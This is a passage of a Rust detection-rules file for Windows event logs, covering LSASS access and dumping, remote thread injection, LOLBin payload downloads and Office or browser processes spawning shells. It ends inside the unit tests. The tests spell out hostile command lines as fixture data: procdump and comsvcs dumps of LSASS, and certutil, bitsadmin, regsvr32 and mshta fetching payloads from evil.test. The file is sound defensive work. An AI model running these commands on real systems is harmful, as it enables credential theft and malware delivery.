//! Process and execution detection rules.

use std::borrow::Cow;

use crate::detect::{Rule, non_empty};
use crate::model::{EventKind, Flag, Severity, TimelineEvent};

const URL_PREVIEW_MAX_CHARS: usize = 100;
const CMD_PREVIEW_MAX_CHARS: usize = 160;

/// Detects suspicious process access targeting the LSASS process or command-line LSASS dumps.
pub struct LsassAccess;

impl Rule for LsassAccess {
    fn id(&self) -> &str {
        "lsass_access"
    }

    fn apply(&self, events: &mut [TimelineEvent]) {
        for event in events {
            let flag = match event.kind {
                EventKind::ProcessAccess => detect_lsass_process_access(event),
                EventKind::ProcessCreate => detect_lsass_dump_command(event),
                _ => None,
            };
            if let Some(flag) = flag {
                event.flags.push(flag);
            }
        }
    }
}

/// Detects remote thread creation injected from one process into another.
pub struct RemoteThread;

impl Rule for RemoteThread {
    fn id(&self) -> &str {
        "remote_thread"
    }

    fn apply(&self, events: &mut [TimelineEvent]) {
        for event in events {
            if let Some(flag) = detect_remote_thread(event) {
                event.flags.push(flag);
            }
        }
    }
}

/// Detects living-off-the-land binaries used to download or decode payloads.
pub struct LolbinDownload;

impl Rule for LolbinDownload {
    fn id(&self) -> &str {
        "lolbin_download"
    }

    fn apply(&self, events: &mut [TimelineEvent]) {
        for event in events {
            if let Some(flag) = detect_lolbin_download(event) {
                event.flags.push(flag);
            }
        }
    }
}

/// Detects Microsoft Office, PDF reader, or browser applications spawning a shell or script host.
pub struct OfficeSpawnsShell;

impl Rule for OfficeSpawnsShell {
    fn id(&self) -> &str {
        "office_spawns_shell"
    }

    fn apply(&self, events: &mut [TimelineEvent]) {
        for event in events {
            if let Some(flag) = detect_office_spawns_shell(event) {
                event.flags.push(flag);
            }
        }
    }
}

fn detect_lsass_process_access(event: &TimelineEvent) -> Option<Flag> {
    const PROCESS_VM_READ: u64 = 0x0010;

    let target = non_empty(event.target.as_deref())?;
    if !file_name(target).eq_ignore_ascii_case("lsass.exe") {
        return None;
    }

    let granted_raw = event
        .details
        .get("granted_access")
        .and_then(|v| v.as_str())
        .and_then(|s| non_empty(Some(s)))?;
    let mask = parse_hex_mask(granted_raw)?;
    if (mask & PROCESS_VM_READ) == 0 {
        return None;
    }

    if let Some(source) = non_empty(event.process.as_deref())
        && is_benign_lsass_reader(source)
    {
        return None;
    }

    let source_display = non_empty(event.process.as_deref())
        .map(sanitize_inline)
        .unwrap_or_else(|| "an unknown process".to_owned());
    let access_display = sanitize_inline(granted_raw.trim());

    Some(Flag {
        rule: Cow::Borrowed("lsass_access"),
        severity: Severity::High,
        reason: format!("{source_display} opened lsass.exe with read access ({access_display})"),
        related: Vec::new(),
        attack: vec![Cow::Borrowed("T1003.001")],
    })
}

fn detect_lsass_dump_command(event: &TimelineEvent) -> Option<Flag> {
    let cmd = non_empty(event.command_line.as_deref())?;
    let lower = cmd.to_ascii_lowercase();
    let actor = command_actor(event.process.as_deref(), cmd);

    let reason = if lower.contains("comsvcs") && lower.contains("minidump") {
        format!(
            "{actor} invokes comsvcs MiniDump to dump process memory: {}",
            truncate_preview(cmd, CMD_PREVIEW_MAX_CHARS)
        )
    } else if lower.contains("procdump") {
        let targets_lsass = lower.contains("lsass");
        let has_ma = contains_flag(&lower, "-ma");
        if targets_lsass {
            format!(
                "{actor} runs procdump targeting lsass: {}",
                truncate_preview(cmd, CMD_PREVIEW_MAX_CHARS)
            )
        } else if has_ma {
            format!(
                "{actor} runs procdump with -ma full memory dump: {}",
                truncate_preview(cmd, CMD_PREVIEW_MAX_CHARS)
            )
        } else {
            return None;
        }
    } else {
        return None;
    };

    Some(Flag {
        rule: Cow::Borrowed("lsass_access"),
        severity: Severity::High,
        reason,
        related: Vec::new(),
        attack: vec![Cow::Borrowed("T1003.001")],
    })
}

fn detect_remote_thread(event: &TimelineEvent) -> Option<Flag> {
    if event.kind != EventKind::RemoteThread {
        return None;
    }

    let source = non_empty(event.process.as_deref())?;
    let target = non_empty(event.target.as_deref())?;

    let source_norm = normalize_win_path(source);
    let target_norm = normalize_win_path(target);
    if source_norm == target_norm {
        return None;
    }

    const USER_WRITABLE_DIRS: &[&str] = &[
        "\\users\\",
        "\\temp\\",
        "\\programdata\\",
        "\\appdata\\",
        "\\windows\\temp\\",
    ];

    let target_is_lsass = file_name(target).eq_ignore_ascii_case("lsass.exe");
    let from_writable_dir = USER_WRITABLE_DIRS.iter().any(|dir| {
        source_norm.contains(dir) || source_norm.starts_with(dir.trim_start_matches('\\'))
    });

    let severity = if target_is_lsass || from_writable_dir {
        Severity::High
    } else {
        Severity::Medium
    };

    Some(Flag {
        rule: Cow::Borrowed("remote_thread"),
        severity,
        reason: format!(
            "{} created a thread in {}",
            sanitize_inline(source),
            sanitize_inline(target)
        ),
        related: Vec::new(),
        attack: vec![Cow::Borrowed("T1055")],
    })
}

fn detect_lolbin_download(event: &TimelineEvent) -> Option<Flag> {
    if event.kind != EventKind::ProcessCreate {
        return None;
    }

    let cmd = non_empty(event.command_line.as_deref())?;
    let lower = cmd.to_ascii_lowercase();
    let tok_file = file_name(first_token(cmd)).to_ascii_lowercase();
    let proc_file = event
        .process
        .as_deref()
        .and_then(|p| non_empty(Some(p)))
        .map(|p| file_name(p).to_ascii_lowercase())
        .unwrap_or_default();

    let is_prog = |expected_stem: &str| -> bool {
        binary_stem(&tok_file) == expected_stem || binary_stem(&proc_file) == expected_stem
    };

    let (reason, techniques): (String, &[&str]) = if is_prog("certutil") {
        let dl_flag = if contains_flag_ci_prefix(&lower, "-urlcache", "/urlcache") {
            Some("-urlcache")
        } else if contains_flag_ci_prefix(&lower, "-verifyctl", "/verifyctl") {
            Some("-verifyctl")
        } else {
            None
        };
        if let (Some(flag), Some(url)) = (dl_flag, extract_http_url(cmd, &lower)) {
            let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
            (
                format!("certutil downloads from {cut} ({flag})"),
                &["T1105", "T1140"],
            )
        } else if contains_flag_ci_prefix(&lower, "-decodehex", "/decodehex") {
            (
                "certutil decodes a hex payload (-decodehex)".to_owned(),
                &["T1105", "T1140"],
            )
        } else if contains_flag_ci_prefix(&lower, "-decode", "/decode") {
            (
                "certutil decodes a payload (-decode)".to_owned(),
                &["T1105", "T1140"],
            )
        } else {
            return None;
        }
    } else if is_prog("bitsadmin") {
        let flag = if contains_flag(&lower, "/transfer") {
            Some("/transfer")
        } else if contains_flag(&lower, "/addfile") {
            Some("/addfile")
        } else {
            None
        }?;
        let url = extract_http_url(cmd, &lower)?;
        let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
        (
            format!("bitsadmin downloads from {cut} ({flag})"),
            &["T1197", "T1105"],
        )
    } else if is_prog("mshta") {
        if let Some(url) = extract_http_url(cmd, &lower) {
            let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
            (
                format!("mshta executes remote payload from {cut}"),
                &["T1218.005"],
            )
        } else if lower.contains("javascript:") {
            (
                "mshta executes inline script (javascript:)".to_owned(),
                &["T1218.005"],
            )
        } else if lower.contains("vbscript:") {
            (
                "mshta executes inline script (vbscript:)".to_owned(),
                &["T1218.005"],
            )
        } else {
            return None;
        }
    } else if is_prog("regsvr32") {
        let (flag, url) = extract_regsvr32_http_arg(cmd, &lower)?;
        let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
        (
            format!("regsvr32 downloads remote scriptlet from {cut} ({flag})"),
            &["T1218.010"],
        )
    } else if is_prog("rundll32") {
        if lower.contains("javascript:") {
            (
                "rundll32 executes inline javascript (javascript:)".to_owned(),
                &["T1218.011"],
            )
        } else if lower.contains("url.dll") && lower.contains("fileprotocolhandler") {
            let url = extract_http_url(cmd, &lower)?;
            let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
            (
                format!("rundll32 downloads from {cut} (url.dll FileProtocolHandler)"),
                &["T1218.011"],
            )
        } else {
            return None;
        }
    } else if is_prog("desktopimgdownldr") {
        let url = extract_after_prefix(cmd, &lower, "/lockscreenurl:")?;
        let reason = if url.is_empty() {
            "desktopimgdownldr downloads via /lockscreenurl:".to_owned()
        } else {
            let cut = truncate_preview(url, URL_PREVIEW_MAX_CHARS);
            format!("desktopimgdownldr downloads from {cut} (/lockscreenurl:)")
        };
        (reason, &["T1105"])
    } else {
        return None;
    };

    Some(Flag {
        rule: Cow::Borrowed("lolbin_download"),
        severity: Severity::Medium,
        reason,
        related: Vec::new(),
        attack: techniques.iter().map(|t| Cow::Borrowed(*t)).collect(),
    })
}

fn detect_office_spawns_shell(event: &TimelineEvent) -> Option<Flag> {
    const OFFICE_OR_PDF_PARENTS: &[&str] = &[
        "winword.exe",
        "excel.exe",
        "powerpnt.exe",
        "outlook.exe",
        "msaccess.exe",
        "mspub.exe",
        "onenote.exe",
        "visio.exe",
        "acrord32.exe",
        "acrobat.exe",
    ];
    const BROWSER_PARENTS: &[&str] = &[
        "chrome.exe",
        "msedge.exe",
        "firefox.exe",
        "iexplore.exe",
        "brave.exe",
    ];
    const SHELL_CHILDREN: &[&str] = &[
        "cmd.exe",
        "powershell.exe",
        "pwsh.exe",
        "wscript.exe",
        "cscript.exe",
        "mshta.exe",
        "rundll32.exe",
        "regsvr32.exe",
        "certutil.exe",
        "bitsadmin.exe",
        "schtasks.exe",
    ];

    if event.kind != EventKind::ProcessCreate {
        return None;
    }

    let parent = non_empty(event.parent_process.as_deref())?;
    let child = non_empty(event.process.as_deref())?;
    let parent_name = file_name(parent);
    let child_name = file_name(child);

    if !SHELL_CHILDREN
        .iter()
        .any(|s| child_name.eq_ignore_ascii_case(s))
    {
        return None;
    }

    let (severity, attack): (Severity, Vec<Cow<'static, str>>) = if OFFICE_OR_PDF_PARENTS
        .iter()
        .any(|p| parent_name.eq_ignore_ascii_case(p))
    {
        (
            Severity::High,
            vec![Cow::Borrowed("T1204.002"), Cow::Borrowed("T1566.001")],
        )
    } else if BROWSER_PARENTS
        .iter()
        .any(|p| parent_name.eq_ignore_ascii_case(p))
    {
        (
            Severity::Medium,
            vec![Cow::Borrowed("T1189"), Cow::Borrowed("T1204")],
        )
    } else {
        return None;
    };

    let parent_disp = sanitize_inline(parent_name);
    let child_disp = sanitize_inline(child_name);
    let reason = match non_empty(event.command_line.as_deref()) {
        Some(cmd) => format!(
            "{parent_disp} started {child_disp}: {}",
            truncate_preview(cmd, CMD_PREVIEW_MAX_CHARS)
        ),
        None => format!("{parent_disp} started {child_disp}"),
    };

    Some(Flag {
        rule: Cow::Borrowed("office_spawns_shell"),
        severity,
        reason,
        related: Vec::new(),
        attack,
    })
}

fn file_name(path: &str) -> &str {
    path.trim().rsplit(['\\', '/']).next().unwrap_or("")
}

fn first_token(cmd: &str) -> &str {
    let trimmed = cmd.trim_start();
    if let Some(rest) = trimmed.strip_prefix('"') {
        return rest.split('"').next().unwrap_or("");
    }
    trimmed.split_whitespace().next().unwrap_or("")
}

fn binary_stem(file_lower: &str) -> &str {
    file_lower.strip_suffix(".exe").unwrap_or(file_lower)
}

fn normalize_win_path(path: &str) -> String {
    path.trim()
        .chars()
        .map(|c| {
            if c == '/' {
                '\\'
            } else {
                c.to_ascii_lowercase()
            }
        })
        .collect()
}

fn parse_hex_mask(raw: &str) -> Option<u64> {
    let trimmed = raw.trim();
    let hex = trimmed
        .strip_prefix("0x")
        .or_else(|| trimmed.strip_prefix("0X"))
        .unwrap_or(trimmed);
    if hex.is_empty() || !hex.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    u64::from_str_radix(hex, 16).ok()
}

fn is_benign_lsass_reader(source: &str) -> bool {
    const SYSTEM32_ALLOWLIST: &[&str] = &[
        "c:\\windows\\system32\\csrss.exe",
        "c:\\windows\\system32\\wininit.exe",
        "c:\\windows\\system32\\services.exe",
        "c:\\windows\\system32\\lsm.exe",
        "c:\\windows\\system32\\svchost.exe",
        "c:\\windows\\system32\\wbem\\wmiprvse.exe",
    ];
    const DEFENDER_PREFIXES: &[&str] = &[
        "c:\\programdata\\microsoft\\windows defender\\",
        "c:\\program files\\windows defender\\",
    ];

    let norm = normalize_win_path(source);
    if SYSTEM32_ALLOWLIST.iter().any(|allowed| norm == *allowed) {
        return true;
    }

    file_name(&norm) == "msmpeng.exe"
        && DEFENDER_PREFIXES
            .iter()
            .any(|prefix| norm.starts_with(prefix))
}

fn command_actor(process: Option<&str>, cmd: &str) -> String {
    if let Some(name) = process
        .and_then(|p| non_empty(Some(p)))
        .map(file_name)
        .filter(|s| !s.is_empty())
    {
        return sanitize_inline(name);
    }
    let tok = file_name(first_token(cmd));
    if tok.is_empty() {
        "process".to_owned()
    } else {
        sanitize_inline(tok)
    }
}

fn contains_flag(lower: &str, flag: &str) -> bool {
    lower
        .split_whitespace()
        .any(|tok| tok.trim_matches(['"', '\'', ',', ';']) == flag)
}

fn contains_flag_ci_prefix(lower: &str, dash_flag: &str, slash_flag: &str) -> bool {
    lower.split_whitespace().any(|tok| {
        let clean = tok.trim_matches(['"', '\'', ',', ';']);
        clean == dash_flag || clean == slash_flag
    })
}

fn extract_http_url<'a>(orig: &'a str, lower: &str) -> Option<&'a str> {
    let idx = match (lower.find("http://"), lower.find("https://")) {
        (Some(a), Some(b)) => a.min(b),
        (Some(a), None) => a,
        (None, Some(b)) => b,
        (None, None) => return None,
    };
    let tail = orig.get(idx..)?;
    Some(take_url_token(tail))
}

fn extract_regsvr32_http_arg<'a>(orig: &'a str, lower: &str) -> Option<(&'static str, &'a str)> {
    // Allow optional quotes around the URL right after `/i:` or `-i:`.
    for (prefix, flag) in [("/i:", "/i:http"), ("-i:", "-i:http")] {
        if let Some(idx) = lower.find(prefix) {
            let after = lower
                .get(idx + prefix.len()..)?
                .trim_start_matches(['"', '\'']);
            if after.starts_with("http://") || after.starts_with("https://") {
                let url = extract_after_prefix(orig, lower, prefix)?;
                return Some((flag, url));
            }
        }
    }
    None
}

fn extract_after_prefix<'a>(orig: &'a str, lower: &str, prefix: &str) -> Option<&'a str> {
    let idx = lower.find(prefix)?;
    let start = idx.saturating_add(prefix.len());
    let rest = orig.get(start..)?.trim_start_matches(['"', '\'']);
    Some(take_url_token(rest))
}

fn take_url_token(s: &str) -> &str {
    let end = s
        .find(|c: char| c.is_whitespace() || c.is_control() || matches!(c, '"' | '\'' | '>' | ')'))
        .unwrap_or(s.len());
    s.get(..end).unwrap_or("")
}

fn sanitize_inline(text: &str) -> String {
    text.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect()
}

fn truncate_preview(text: &str, max_chars: usize) -> String {
    let sanitized = sanitize_inline(text.trim());
    if sanitized.chars().nth(max_chars).is_none() {
        return sanitized;
    }
    let keep = max_chars.saturating_sub(3);
    match sanitized.char_indices().nth(keep) {
        Some((idx, _)) => format!("{}...", &sanitized[..idx]),
        None => sanitized,
    }
}

#[cfg(test)]
mod tests {
    use jiff::Timestamp;
    use serde_json::json;

    use super::*;
    use crate::model::SourceKind;

    fn ts() -> Timestamp {
        Timestamp::from_second(1_700_000_000).unwrap()
    }

    fn process_access(
        source: Option<&str>,
        target: Option<&str>,
        granted: Option<&str>,
    ) -> TimelineEvent {
        let mut ev = TimelineEvent::new(
            ts(),
            "SRV1",
            SourceKind::Evtx,
            EventKind::ProcessAccess,
            "Sysmon.evtx",
        );
        ev.process = source.map(str::to_owned);
        ev.target = target.map(str::to_owned);
        if let Some(mask) = granted {
            ev.details.insert("granted_access".to_owned(), json!(mask));
        }
        ev
    }

    fn process_create(
        process: Option<&str>,
        parent: Option<&str>,
        cmd: Option<&str>,
    ) -> TimelineEvent {
        let mut ev = TimelineEvent::new(
            ts(),
            "SRV1",
            SourceKind::Evtx,
            EventKind::ProcessCreate,
            "Sysmon.evtx",
        );
        ev.process = process.map(str::to_owned);
        ev.parent_process = parent.map(str::to_owned);
        ev.command_line = cmd.map(str::to_owned);
        ev
    }

    fn remote_thread(source: Option<&str>, target: Option<&str>) -> TimelineEvent {
        let mut ev = TimelineEvent::new(
            ts(),
            "SRV1",
            SourceKind::Evtx,
            EventKind::RemoteThread,
            "Sysmon.evtx",
        );
        ev.process = source.map(str::to_owned);
        ev.target = target.map(str::to_owned);
        ev
    }

    #[test]
    fn lsass_access_flags_non_allowlisted_vm_read_and_preserves_details() {
        let mut events = vec![
            process_access(
                Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                Some(r"C:\Windows\system32\lsass.exe"),
                Some("0x1010"),
            ),
            process_access(
                Some(r"c:\python27\python.exe"),
                Some(r"C:\Windows\system32\lsass.exe"),
                Some("0x1410"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\LSASS.EXE"),
                Some("0X0010"),
            ),
            process_access(
                Some(r"C:/Tools/y.exe"),
                Some(r"C:/Windows/System32/lsass.exe"),
                Some("1fffff"),
            ),
            process_access(None, Some(r"C:\Windows\System32\lsass.exe"), Some("0x0010")),
        ];

        LsassAccess.apply(&mut events);

        for ev in &events {
            assert_eq!(ev.flags.len(), 1, "expected flag on {:?}", ev.process);
            assert_eq!(ev.flags[0].rule, "lsass_access");
            assert_eq!(ev.flags[0].severity, Severity::High);
            assert_eq!(ev.flags[0].attack, ["T1003.001"]);
        }
        assert_eq!(
            events[0].flags[0].reason,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe opened lsass.exe with read access (0x1010)"
        );
    }

    #[test]
    fn lsass_access_skips_benign_sources_but_flags_relocated_copies() {
        let benign = [
            r"C:\Windows\System32\csrss.exe",
            r"c:\windows\system32\WININIT.EXE",
            r"C:\Windows\system32\services.exe",
            r"C:\Windows\System32\lsm.exe",
            r"C:/Windows/System32/svchost.exe",
            r"C:\Windows\System32\wbem\WmiPrvSE.exe",
            r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.23050.5-0\MsMpEng.exe",
            r"C:\Program Files\Windows Defender\msmpeng.exe",
        ];
        let mut benign_events: Vec<_> = benign
            .iter()
            .map(|p| {
                process_access(
                    Some(p),
                    Some(r"C:\Windows\System32\lsass.exe"),
                    Some("0x1010"),
                )
            })
            .collect();

        LsassAccess.apply(&mut benign_events);
        for ev in &benign_events {
            assert!(ev.flags.is_empty(), "should skip {:?}", ev.process);
        }

        let relocated_copies = [
            r"C:\Users\Public\svchost.exe",
            r"C:\Windows\Temp\csrss.exe",
            r"C:\Users\Public\MsMpEng.exe",
            r"C:\ProgramData\Microsoft\Windows Defender\other.exe",
            r"C:\Windows\SysWOW64\services.exe",
        ];
        let mut flagged_events: Vec<_> = relocated_copies
            .iter()
            .map(|p| {
                process_access(
                    Some(p),
                    Some(r"C:\Windows\System32\lsass.exe"),
                    Some("0x1010"),
                )
            })
            .collect();

        LsassAccess.apply(&mut flagged_events);
        for ev in &flagged_events {
            assert_eq!(
                ev.flags.len(),
                1,
                "relocated copy should flag {:?}",
                ev.process
            );
        }
    }

    #[test]
    fn lsass_access_flags_fake_wmiprvse_under_system32_and_skips_wbem_wmiprvse() {
        let mut events = vec![
            process_access(
                Some(r"C:\Windows\System32\wmiprvse.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("0x1010"),
            ),
            process_access(
                Some(r"C:\Windows\System32\wbem\WmiPrvSE.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("0x1010"),
            ),
        ];

        LsassAccess.apply(&mut events);

        assert_eq!(events[0].flags.len(), 1);
        assert_eq!(events[0].flags[0].rule, "lsass_access");
        assert!(events[1].flags.is_empty());
    }

    #[test]
    fn lsass_access_ignores_missing_bit_unparsable_mask_and_other_targets() {
        let mut events = vec![
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\winlogon.exe"),
                Some("0x1410"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("0x1000"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("0x1400"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("not_hex"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                Some("+0x10"),
            ),
            process_access(
                Some(r"C:\Tools\x.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
                None,
            ),
            process_access(Some(r"C:\Tools\x.exe"), None, Some("0x1010")),
        ];

        LsassAccess.apply(&mut events);
        assert!(events.iter().all(|e| e.flags.is_empty()));
    }

    #[test]
    fn lsass_access_flags_comsvcs_and_procdump_commands_and_skips_negatives() {
        let mut positives = vec![
            process_create(
                Some(r"C:\Windows\System32\rundll32.exe"),
                None,
                Some("rundll32 C:\\windows\\System32\\comsvcs.dll, MiniDump 624 out.dmp full"),
            ),
            process_create(
                Some(r"C:\Tools\procdump64.exe"),
                None,
                Some("procdump64.exe -accepteula -ma lsass.exe lsass.dmp"),
            ),
            process_create(
                Some(r"C:\Tools\procdump.exe"),
                None,
                Some("procdump -ma 472 out.dmp"),
            ),
            process_create(None, None, Some("procdump.exe lsass.exe dump.dmp")),
        ];

        LsassAccess.apply(&mut positives);
        assert_eq!(positives[0].flags.len(), 1);
        assert!(positives[0].flags[0].reason.contains("comsvcs"));
        for ev in &positives[1..] {
            assert_eq!(
                ev.flags.len(),
                1,
                "expected procdump hit: {:?}",
                ev.command_line
            );
            assert!(ev.flags[0].reason.to_ascii_lowercase().contains("procdump"));
            assert_eq!(ev.flags[0].severity, Severity::High);
            assert_eq!(ev.flags[0].attack, ["T1003.001"]);
        }

        let mut negatives = vec![
            process_create(
                Some(r"C:\Windows\System32\rundll32.exe"),
                None,
                Some("rundll32 comsvcs.dll, DllRegisterServer"),
            ),
            process_create(
                Some(r"C:\Tools\other.exe"),
                None,
                Some("custom.exe MiniDump 624 out.dmp"),
            ),
            process_create(
                Some(r"C:\Tools\procdump.exe"),
                None,
                Some("procdump.exe -e -h myservice.exe"),
            ),
            process_create(
                Some(r"C:\Tools\procdump-master.exe"),
                None,
                Some("procdump-master.exe -h myapp.exe"),
            ),
            process_create(Some(r"C:\Tools\procdump.exe"), None, None),
        ];

        LsassAccess.apply(&mut negatives);
        assert!(negatives.iter().all(|e| e.flags.is_empty()));
    }

    #[test]
    fn remote_thread_assigns_high_and_medium_and_skips_same_image() {
        let mut high_events = vec![
            remote_thread(
                Some(r"C:\Users\IEUser\Desktop\info.rar\jjs.exe"),
                Some(r"C:\Windows\System32\svchost.exe"),
            ),
            remote_thread(
                Some(r"C:\Windows\System32\notepad.exe"),
                Some(r"C:\Windows\System32\lsass.exe"),
            ),
            remote_thread(
                Some(r"C:\Temp\a.exe"),
                Some(r"C:\Windows\System32\notepad.exe"),
            ),
            remote_thread(
                Some(r"C:\ProgramData\a.exe"),
                Some(r"C:\Windows\System32\notepad.exe"),
            ),
            remote_thread(
                Some(r"C:\Custom\AppData\Roaming\a.exe"),
                Some(r"C:\Windows\System32\notepad.exe"),
            ),
            remote_thread(
                Some(r"C:/Windows/Temp/a.exe"),
                Some(r"C:/Windows/System32/notepad.exe"),
            ),
        ];

        RemoteThread.apply(&mut high_events);
        for ev in &high_events {
            assert_eq!(ev.flags.len(), 1, "expected high on {:?}", ev.process);
            assert_eq!(ev.flags[0].rule, "remote_thread");
            assert_eq!(ev.flags[0].severity, Severity::High);
            assert_eq!(ev.flags[0].attack, ["T1055"]);
        }
        assert_eq!(
            high_events[0].flags[0].reason,
            r"C:\Users\IEUser\Desktop\info.rar\jjs.exe created a thread in C:\Windows\System32\svchost.exe"
        );

        let mut medium_events = vec![remote_thread(
            Some(r"C:\Windows\System32\services.exe"),
            Some(r"C:\Windows\System32\svchost.exe"),
        )];
        RemoteThread.apply(&mut medium_events);
        assert_eq!(medium_events[0].flags.len(), 1);
        assert_eq!(medium_events[0].flags[0].severity, Severity::Medium);
        assert_eq!(medium_events[0].flags[0].attack, ["T1055"]);

        let mut negatives = vec![
            remote_thread(
                Some(r"C:\Windows\System32\svchost.exe"),
                Some(r"c:/windows/system32/SVCHOST.EXE"),
            ),
            remote_thread(None, Some(r"C:\Windows\System32\svchost.exe")),
            remote_thread(Some(r"C:\Users\a.exe"), None),
        ];
        RemoteThread.apply(&mut negatives);
        assert!(negatives.iter().all(|e| e.flags.is_empty()));
    }

    #[test]
    fn lolbin_download_matches_all_rows_and_cuts_long_urls() {
        let long_url = format!("https://example.invalid/{}/payload.exe", "a".repeat(120));
        let mut events = vec![
            process_create(
                Some(r"C:\Windows\System32\certutil.exe"),
                None,
                Some(&format!("certutil -urlcache -split -f {long_url} out.exe")),
            ),
            process_create(
                None,
                None,
                Some("certutil.exe -verifyctl -f http://evil.test/stage.bin"),
            ),
            process_create(None, None, Some("certutil -decode enc.txt payload.exe")),
            process_create(
                Some(r"C:\Windows\System32\certutil.exe"),
                None,
                Some("certutil.exe -decodehex hex.txt payload.dll"),
            ),
            process_create(
                Some(r"C:\Windows\System32\bitsadmin.exe"),
                None,
                Some(
                    "bitsadmin /transfer myjob /download /priority high http://evil.test/a.exe C:\\Temp\\a.exe",
                ),
            ),
            process_create(
                None,
                None,
                Some("bitsadmin.exe /addfile job https://evil.test/b.dll C:\\Temp\\b.dll"),
            ),
            process_create(
                Some(r"C:\Windows\System32\mshta.exe"),
                None,
                Some("mshta.exe http://evil.test/run.hta"),
            ),
            process_create(
                None,
                None,
                Some("mshta javascript:a=GetObject('script:http://x')"),
            ),
            process_create(
                None,
                None,
                Some("mshta vbscript:Execute(\"CreateObject(...)\")"),
            ),
            process_create(
                Some(r"C:\Windows\System32\regsvr32.exe"),
                None,
                Some("regsvr32 /s /n /u /i:http://evil.test/file.sct scrobj.dll"),
            ),
            process_create(
                None,
                None,
                Some("regsvr32.exe -s -u -n -i:\"https://evil.test/file.sct\" scrobj.dll"),
            ),
            process_create(
                Some(r"C:\Windows\System32\rundll32.exe"),
                None,
                Some(
                    "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write()",
                ),
            ),
            process_create(
                None,
                None,
                Some("rundll32 url.dll,FileProtocolHandler https://evil.test/drop.exe"),
            ),
            process_create(
                Some(r"C:\Windows\System32\desktopimgdownldr.exe"),
                None,
                Some("desktopimgdownldr.exe /lockscreenurl:https://evil.test/img.jpg /regKey:x"),
            ),
            // Matched via event.process when first token differs.
            process_create(
                Some(r"C:\Temp\renamed_certutil\certutil.exe"),
                None,
                Some("c.exe -urlcache -f http://evil.test/a.exe"),
            ),
        ];

        LolbinDownload.apply(&mut events);

        for ev in &events {
            assert_eq!(ev.flags.len(), 1, "expected flag on {:?}", ev.command_line);
            assert_eq!(ev.flags[0].rule, "lolbin_download");
            assert_eq!(ev.flags[0].severity, Severity::Medium);
        }

        // URL cut to <= 100 chars (~100 chars).
        assert!(events[0].flags[0].reason.contains("... (-urlcache)"));
        assert!(!events[0].flags[0].reason.contains(&"a".repeat(110)));
        assert_eq!(events[0].flags[0].attack, ["T1105", "T1140"]);
        assert_eq!(events[1].flags[0].attack, ["T1105", "T1140"]);
        assert_eq!(events[2].flags[0].attack, ["T1105", "T1140"]);
        assert_eq!(events[3].flags[0].attack, ["T1105", "T1140"]);
        assert_eq!(events[4].flags[0].attack, ["T1197", "T1105"]);
        assert_eq!(events[5].flags[0].attack, ["T1197", "T1105"]);
        assert_eq!(events[6].flags[0].attack, ["T1218.005"]);
        assert_eq!(events[7].flags[0].attack, ["T1218.005"]);
        assert_eq!(events[8].flags[0].attack, ["T1218.005"]);
        assert_eq!(events[9].flags[0].attack, ["T1218.010"]);
        assert_eq!(events[10].flags[0].attack, ["T1218.010"]);
        assert_eq!(events[11].flags[0].attack, ["T1218.011"]);
        assert_eq!(events[12].flags[0].attack, ["T1218.011"]);
        assert_eq!(events[13].flags[0].attack, ["T1105"]);
        assert_eq!(events[14].flags[0].attack, ["T1105", "T1140"]);
    }

    #[test]
    fn lolbin_download_ignores_negative_cases() {
        let mut events = vec![
            // Missing http URL for urlcache/verifyctl/bitsadmin.
            process_create(
                Some(r"C:\Windows\System32\certutil.exe"),
                None,
                Some("certutil.exe -urlcache"),
            ),
            process_create(
                Some(r"C:\Windows\System32\certutil.exe"),
                None,
                Some("certutil.exe -verifyctl cert.pem"),
            ),
            // Unrelated certutil flag and filename containing "-decode".
            process_create(
                Some(r"C:\Windows\System32\certutil.exe"),
                None,
                Some("certutil.exe -encode my-decoded.bin out.b64"),
            ),
            process_create(
                Some(r"C:\Windows\System32\bitsadmin.exe"),
                None,
                Some("bitsadmin.exe /transfer job C:\\a.exe C:\\b.exe"),
            ),
            process_create(
                Some(r"C:\Windows\System32\bitsadmin.exe"),
                None,
                Some("bitsadmin.exe /complete myjob"),
            ),
            // Local HTA without http/javascript/vbscript.
            process_create(
                Some(r"C:\Windows\System32\mshta.exe"),
                None,
                Some("mshta.exe C:\\Program Files\\App\\ui.hta"),
            ),
            // Local DLL registration without /i:http.
            process_create(
                Some(r"C:\Windows\System32\regsvr32.exe"),
                None,
                Some("regsvr32.exe /s /i:calc.dll scrobj.dll"),
            ),
            // rundll32 missing FileProtocolHandler or http URL.
            process_create(
                Some(r"C:\Windows\System32\rundll32.exe"),
                None,
                Some("rundll32.exe url.dll,FileProtocolHandler C:\\doc.pdf"),
            ),
            process_create(
                Some(r"C:\Windows\System32\rundll32.exe"),
                None,
                Some("rundll32.exe shell32.dll,OpenAs_RunDLL http://example.com"),
            ),
            // desktopimgdownldr without /lockscreenurl:.
            process_create(
                Some(r"C:\Windows\System32\desktopimgdownldr.exe"),
                None,
                Some("desktopimgdownldr.exe /regKey:x"),
            ),
            // Wrong binary name even with lolbin flags.
            process_create(
                Some(r"C:\Windows\System32\cmd.exe"),
                None,
                Some("cmd.exe /c echo -urlcache http://evil.test/x"),
            ),
        ];

        // Wrong event kind.
